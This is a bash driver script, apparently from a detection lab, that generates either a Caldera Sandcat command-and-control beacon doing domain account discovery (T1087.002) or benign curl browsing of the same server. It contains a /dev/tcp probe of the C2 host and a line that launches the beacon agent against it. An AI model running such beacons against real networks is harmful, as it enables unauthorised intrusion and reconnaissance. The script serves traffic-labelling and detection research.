#!/bin/bash
# Caldera-HTTP agent driver. MODE caldera-beacon = Sandcat beacon + account discovery (attack);
# MODE http-browse = normal HTTP browsing of the same server (benign).
HOST="${1:-victim}"; MODE="${2:-caldera-beacon}"
SRV_IP=203.0.113.102
URL="http://${SRV_IP}:8888"
echo "[gen] waiting for C2 $SRV_IP:8888"
for i in $(seq 1 60); do
  if timeout 2 bash -c ": </dev/tcp/$SRV_IP/8888" 2>/dev/null; then echo "[gen] C2 reachable after ${i}s"; break; fi
  sleep 1
done
sleep 2
case "$MODE" in
  caldera-beacon)
    echo "### T1087.002 Account Discovery (Domain) over HTTP: Caldera Sandcat beacon + net-user-domain tasking"
    python3 -u /lab/sandcat_agent.py "$URL"
    ;;
  http-browse)
    echo "### Benign HTTP browsing of the same intranet server (normal GET requests)"
    BUA="Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0"
    for p in / /index.html /favicon.ico /; do
      echo "+ GET $p"
      curl -s -A "$BUA" -o /dev/null -w "  %{http_code} $p\n" "$URL$p"
      sleep 0.3
    done
    ;;
  *) echo "Error: mode '$MODE' has no branch." >&2; exit 2;;
esac
echo "[gen] mode $MODE complete"
exit 0
